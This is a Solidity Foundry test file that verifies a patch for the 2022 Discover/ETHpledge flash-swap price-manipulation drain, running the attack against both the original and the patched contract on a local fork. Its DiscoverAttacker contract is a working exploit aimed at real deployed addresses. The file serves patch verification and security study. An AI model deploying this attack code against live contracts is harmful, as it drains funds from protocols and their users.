// SPDX-License-Identifier: UNLICENSED
pragma solidity 0.8.10;

import "forge-std/Test.sol";

// Patch verification for the Discover / ETHpledge (June 2022) spot-price payout drain.
//
// The fix (patch/fix.diff): team() and ETHreceive() no longer overwrite _swapprice with
// getprice(), the raw balanceOf ratio of the BUSD/Discover pair (_lpaddr = 0x92f961…).
// Payouts use the stored _swapprice (settable only via the existing set_bl()). The
// patched runtime in patch/runtime/<address>.hex is the patched source (patch/src/...)
// compiled with the on-chain contract's exact compiler settings; it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM Playground
// runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2022-06-Discover_exp --match-path test/Discover_patch.sol -vv

interface IERC20Min {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IPairMin {
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
}

interface IETHpledge {
    function pledgein(address fatheraddr, uint256 amountt) external returns (bool);
    function ETHreceive() external returns (bool);
    function getprice() external view returns (uint256);
    function _swapprice() external view returns (uint256);
    function _lpaddr() external view returns (address);
    function getmypledgein(address)
        external
        view
        returns (uint256, uint256, uint256, uint256, uint256, uint256, uint256, uint256);
}

IETHpledge constant PLEDGE = IETHpledge(0xe732a7bD6706CBD6834B300D7c56a8D2096723A7);
IERC20Min constant BUSD = IERC20Min(0x55d398326f99059fF775485246999027B3197955);
IERC20Min constant DISCOVER = IERC20Min(0x5908E4650bA07a9cf9ef9FD55854D4e1b700A267);
IPairMin constant PAIR = IPairMin(0x92f961B6bb19D35eedc1e174693aAbA85Ad2425d); // = ETHpledge._lpaddr
address constant FATHER = 0xAb21300fA507Ab30D50c3A5D1Cad617c19E83930; // attacker-controlled inviter

/// The DeFiHackLabs attack from test/Discover_exp.sol, moved into its own contract so it
/// can run against both versions: flash-swap BUSD out of the price pair, pledge inside
/// the callback (while the pair holds only 0.777 BUSD), repay the swap.
contract DiscoverAttacker {
    uint256 public constant FLASH = 19_810_777_285_664_651_588_959;
    uint256 public constant STAKE = 2_000 ether;
    uint256 public priceSeenInCallback;

    function run() external {
        BUSD.approve(address(PLEDGE), type(uint256).max);
        PAIR.swap(FLASH, 0, address(this), abi.encode(address(this), FLASH));
    }

    function pancakeCall(address, uint256 amount0, uint256, bytes calldata) external {
        priceSeenInCallback = PLEDGE.getprice(); // the spot price the vulnerable team() reads
        PLEDGE.pledgein(FATHER, STAKE);
        BUSD.transfer(address(PAIR), amount0 * 1000 / 997 + 1); // repay (the PoC deals the shortfall)
    }
}

contract DiscoverPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xe732a7bd6706cbd6834b300d7c56a8d2096723a7.hex";
    uint256 constant VULN_PAYOUT = 62_536_761_454_652_895_417_957; // output.txt / Playground expected profit
    uint256 constant FAIR_PAYOUT = 2_452_662_872_868_332_446; // 4e18 * 1e18 / stored 1.6309e18

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 18_446_845); // same fork as test/Discover_exp.sol
        vm.label(address(PLEDGE), "ETHpledge");
        vm.label(address(PAIR), "BUSD/Discover pair (_lpaddr)");
        vm.label(FATHER, "attacker inviter");
    }

    function _applyPatch() internal {
        vm.etch(address(PLEDGE), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _attack() internal returns (DiscoverAttacker attacker, uint256 treasuryBefore, uint256 fatherBefore) {
        treasuryBefore = DISCOVER.balanceOf(address(PLEDGE));
        fatherBefore = DISCOVER.balanceOf(FATHER);
        attacker = new DiscoverAttacker{salt: bytes32(uint256(0xd15c))}();
        // 2,000 BUSD stake + swap fee; the original PoC deals this shortfall inside the callback.
        deal(address(BUSD), address(attacker), 2_100 ether);
        attacker.run();
    }

    /// Control: on the original code the pledge pays the inviter 62,536.76 Discover.
    function test_vulnerable_drainsDiscoverTreasury() public {
        (DiscoverAttacker attacker, uint256 treasuryBefore, uint256 fatherBefore) = _attack();
        uint256 gained = DISCOVER.balanceOf(FATHER) - fatherBefore;
        emit log_named_decimal_uint("vulnerable: spot price read in callback", attacker.priceSeenInCallback(), 18);
        emit log_named_decimal_uint("vulnerable: inviter Discover gained", gained, 18);
        emit log_named_decimal_uint("vulnerable: treasury lost", treasuryBefore - DISCOVER.balanceOf(address(PLEDGE)), 18);
        assertEq(gained, VULN_PAYOUT, "vulnerable payout");
        assertEq(treasuryBefore - DISCOVER.balanceOf(address(PLEDGE)), VULN_PAYOUT);
    }

    /// The patched contract: the same flash-swap attack still drives the pair's spot price
    /// down, but the payout uses the stored price and is the normal 4-BUSD bonus.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 storedPrice = PLEDGE._swapprice();
        (DiscoverAttacker attacker, uint256 treasuryBefore, uint256 fatherBefore) = _attack();
        uint256 gained = DISCOVER.balanceOf(FATHER) - fatherBefore;
        uint256 lost = treasuryBefore - DISCOVER.balanceOf(address(PLEDGE));
        emit log_named_decimal_uint("patched: spot price in callback (now unused)", attacker.priceSeenInCallback(), 18);
        emit log_named_decimal_uint("patched: stored _swapprice used", PLEDGE._swapprice(), 18);
        emit log_named_decimal_uint("patched: inviter Discover gained", gained, 18);
        emit log_named_decimal_uint("patched: treasury lost", lost, 18);

        assertLt(attacker.priceSeenInCallback(), storedPrice / 10_000, "the spot price is still manipulated");
        assertEq(PLEDGE._swapprice(), storedPrice, "stored price not overwritten by the spot read");
        assertEq(gained, 4 ether * 1e18 / storedPrice, "bonus = 4 BUSD at the stored price");
        assertEq(gained, FAIR_PAYOUT);
        assertEq(lost, FAIR_PAYOUT, "treasury only pays the normal bonus");
        assertLt(lost * 25_000, VULN_PAYOUT, "over 25,000x less than the vulnerable payout");
    }

    /// The patch keeps the pledge cycle working: an honest pledge pays the inviter's team
    /// bonus and, after the lock, ETHreceive() returns the principal plus the Discover yield,
    /// all priced at the stored _swapprice.
    function test_patched_pledgeAndReceiveStillWork() public {
        _applyPatch();
        uint256 price = PLEDGE._swapprice();
        address bob = makeAddr("bob"); // inviter
        address alice = makeAddr("alice");
        deal(address(BUSD), bob, 10 ether);
        deal(address(BUSD), alice, 2_000 ether);

        vm.startPrank(bob);
        BUSD.approve(address(PLEDGE), type(uint256).max);
        PLEDGE.pledgein(makeAddr("carol"), 10 ether); // bob must hold a pledge to earn team bonus
        vm.stopPrank();

        uint256 bobDiscBefore = DISCOVER.balanceOf(bob);
        vm.startPrank(alice);
        BUSD.approve(address(PLEDGE), type(uint256).max);
        PLEDGE.pledgein(bob, 2_000 ether);
        vm.stopPrank();
        // alice's 2,000 BUSD makes bob level 1: rate 2/1000 -> 4 BUSD of Discover
        assertEq(DISCOVER.balanceOf(bob) - bobDiscBefore, 4 ether * 1e18 / price, "team bonus at stored price");

        (uint256 pledged, uint256 unlock,,,, uint256 income,,) = PLEDGE.getmypledgein(alice);
        assertEq(pledged, 2_000 ether);
        vm.warp(unlock + 1);

        uint256 busdBefore = BUSD.balanceOf(alice);
        uint256 discBefore = DISCOVER.balanceOf(alice);
        vm.prank(alice);
        PLEDGE.ETHreceive();
        uint256 principal = 2_000 ether * (900 - income) / 1000;
        uint256 yieldDisc = (2_000 ether * (100 + 2 * income) / 1000) * 1e18 / price;
        emit log_named_decimal_uint("patched: alice BUSD principal back", BUSD.balanceOf(alice) - busdBefore, 18);
        emit log_named_decimal_uint("patched: alice Discover yield", DISCOVER.balanceOf(alice) - discBefore, 18);
        assertEq(BUSD.balanceOf(alice) - busdBefore, principal, "principal returned");
        assertEq(DISCOVER.balanceOf(alice) - discBefore, yieldDisc, "yield at stored price");
        assertEq(PLEDGE._swapprice(), price, "price unchanged");
    }
}
